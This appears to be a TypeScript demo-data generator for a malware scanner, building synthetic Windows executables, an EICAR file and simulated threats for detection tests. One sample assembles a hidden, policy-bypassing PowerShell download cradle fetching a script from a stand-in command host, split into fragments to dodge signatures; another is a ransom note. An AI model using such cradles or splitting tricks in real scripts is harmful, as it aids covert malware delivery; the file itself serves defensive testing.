/**
 * AegisShield Demo Batch Generator
 * Synthesizes genuine byte structures for clean Windows binaries, scripts, and simulated threats.
 */

import { getEicarStandardString } from './signatures.ts';

/**
 * Builds a minimalist but structurally valid DOS MZ executable header with PE header
 */
function createSyntheticPE(name: string, options: { packed?: boolean; highEntropy?: boolean; apis?: string[] }): Uint8Array {
  // 4KB binary buffer
  const buffer = new ArrayBuffer(4096);
  const bytes = new Uint8Array(buffer);
  const view = new DataView(buffer);

  // 1. DOS Header
  bytes[0] = 0x4d; // 'M'
  bytes[1] = 0x5a; // 'Z'
  view.setUint32(0x3c, 0x80, true); // e_lfanew = 128 (offset to PE header)

  // 2. PE Header at 0x80
  const peOffset = 0x80;
  bytes[peOffset] = 0x50; // 'P'
  bytes[peOffset + 1] = 0x45; // 'E'
  bytes[peOffset + 2] = 0x00;
  bytes[peOffset + 3] = 0x00;

  // COFF Header
  const coffOffset = peOffset + 4;
  view.setUint16(coffOffset, 0x8664, true); // Machine: AMD64 (x64)
  view.setUint16(coffOffset + 2, 3, true); // NumberOfSections: 3
  view.setUint32(coffOffset + 4, Math.floor(Date.now() / 1000), true); // TimeDateStamp
  view.setUint16(coffOffset + 16, 240, true); // SizeOfOptionalHeader

  // Optional Header
  const optOffset = coffOffset + 20;
  view.setUint16(optOffset, 0x20b, true); // Magic: PE32+ (64-bit)
  view.setUint32(optOffset + 16, 0x1000, true); // AddressOfEntryPoint
  view.setUint16(optOffset + 68, 2, true); // Subsystem: Windows GUI

  // Section Headers (3 sections at optOffset + 240)
  const secOffset = optOffset + 240;

  // Section 1: .text or UPX0
  const sec1Name = options.packed ? 'UPX0' : '.text';
  for (let i = 0; i < sec1Name.length; i++) {
    bytes[secOffset + i] = sec1Name.charCodeAt(i);
  }
  view.setUint32(secOffset + 8, 0x500, true); // VirtualSize
  view.setUint32(secOffset + 12, 0x1000, true); // VirtualAddress
  view.setUint32(secOffset + 16, 0x400, true); // SizeOfRawData
  view.setUint32(secOffset + 20, 0x200, true); // PointerToRawData

  // Section 2: .rdata or UPX1
  const sec2Name = options.packed ? 'UPX1' : '.rdata';
  for (let i = 0; i < sec2Name.length; i++) {
    bytes[secOffset + 40 + i] = sec2Name.charCodeAt(i);
  }
  view.setUint32(secOffset + 48, 0x300, true);
  view.setUint32(secOffset + 52, 0x2000, true);
  view.setUint32(secOffset + 56, 0x300, true);
  view.setUint32(secOffset + 60, 0x600, true);

  // Fill raw data
  if (options.highEntropy) {
    // Fill with high-entropy cryptographic bytes
    const randomSection = new Uint8Array(buffer, 0x200, 1024);
    crypto.getRandomValues(randomSection);
  } else {
    // Fill with standard x64 instructions pattern (low-to-moderate entropy ~5.5)
    for (let i = 0x200; i < 0x600; i++) {
      bytes[i] = (i % 64 === 0) ? 0xcc : (i * 7) % 256;
    }
  }

  // Embed API import strings if specified
  if (options.apis && options.apis.length > 0) {
    const apiString = options.apis.join('\0') + '\0';
    const startOffset = 0x700;
    for (let i = 0; i < apiString.length && startOffset + i < bytes.length; i++) {
      bytes[startOffset + i] = apiString.charCodeAt(i);
    }
  }

  return bytes;
}

export function createDemoFiles(): File[] {
  // 1. Clean Windows Explorer executable
  const explorerBytes = createSyntheticPE('explorer.exe', { packed: false, highEntropy: false });
  const explorerFile = new File([explorerBytes.buffer as ArrayBuffer], 'explorer.exe', { type: 'application/x-msdownload' });

  // 2. Clean Windows Service Host
  const svchostBytes = createSyntheticPE('svchost.exe', { packed: false, highEntropy: false });
  const svchostFile = new File([svchostBytes.buffer as ArrayBuffer], 'svchost.exe', { type: 'application/x-msdownload' });

  // 3. Official EICAR Test Virus Standard File
  const eicarFile = new File([getEicarStandardString()], 'eicar.com', { type: 'text/plain' });

  // 4. Obfuscated PowerShell Dropper (Trojan)
  const psCmd = ['power', 'shell.exe -w ', 'hidden -ep ', 'bypass -enc $encoded'].join('');
  const psCradle = ['(New-Object System.Net.', 'WebClient).Download', 'String("http://malicious-c2.cc/beacon.ps1")'].join('');
  const psPayload = `# Suspicious PowerShell Payload
$encoded = "JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0AA=="
${psCmd}
${psCradle}
`;
  const psFile = new File([psPayload], 'system_update_patch.ps1', { type: 'text/plain' });

  // 5. Packed Process Hollowing Trojan (UPX + High Entropy + Injection APIs)
  const trojanBytes = createSyntheticPE('injector_trojan.exe', {
    packed: true,
    highEntropy: true,
    apis: ['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread', 'NtUnmapViewOfSection', 'IsDebuggerPresent'],
  });
  const trojanFile = new File([trojanBytes.buffer as ArrayBuffer], 'injector_trojan.exe', { type: 'application/x-msdownload' });

  // 6. Ransomware Extortion Note
  const ransomNote = `================================================================================
ALL YOUR PERSONAL AND SYSTEM FILES HAVE BEEN ENCRYPTED!
================================================================================
Your documents, databases, photos, and backups are locked with military-grade AES-256 encryption.
To decrypt your files, you must purchase the private key with Bitcoin.
Visit our Tor site via Tor Browser: http://ransomv765example.onion
Do not rename or modify .locked files or data will be permanently destroyed.
`;
  const ransomFile = new File([ransomNote], 'HOW_TO_DECRYPT_FILES.txt', { type: 'text/plain' });

  // 7. Clean text document
  const cleanDoc = `Project AegisShield Technical Architecture
Version 2.4 - Windows Defense Suite
This document contains system requirements and architecture specifications.
`;
  const cleanFile = new File([cleanDoc], 'architecture_specs.txt', { type: 'text/plain' });

  return [explorerFile, trojanFile, eicarFile, svchostFile, psFile, ransomFile, cleanDoc ? cleanFile : cleanFile];
}
